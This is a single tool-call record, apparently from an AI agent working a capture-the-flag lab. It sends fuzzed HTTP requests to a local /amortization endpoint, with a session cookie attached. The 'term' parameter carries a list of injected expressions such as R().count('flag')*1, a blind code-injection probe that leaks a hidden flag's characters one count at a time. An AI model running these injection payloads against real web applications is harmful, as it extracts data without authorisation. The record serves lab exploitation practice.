# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":10,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y"},"include-code":"200","max-body-size":60,"max-requests":24,"packet":"GET /amortization?term={{params(expr)}} HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n","timeout":10,"variables":{"expr":["R().count(%27flag%27)*1","R().count(%27FLAG%27)*1","R().count(%27CTF%27)*1","R().count(%27ctf%27)*1","R().count(%27f%27)*1","R().count(%27F%27)*1","R().count(%27%7B%27)*1","R().count(%27{%27)*1","R().count(%27-%27)*1","R().count(%27_%27)*1","R().count(%27d%27)*1","R().count(%27a%27)*1","R().count(%27g%27)*1","R().count(%27z%27)*1","R().count(%27q%27)*1","R().count(%27 %27)*1","R().count(%27.\u00027)*1","R().count(%270%27)*1","R().count(%271%27)*1","R().count(%279%27)*1","R().count(%27m%27)*1","R().count(%27y%27)*1","R().count(%27e%27)*1","R().count(%27t%27)*1"]}},"identifier":"flag_char_presence_scan"}
```

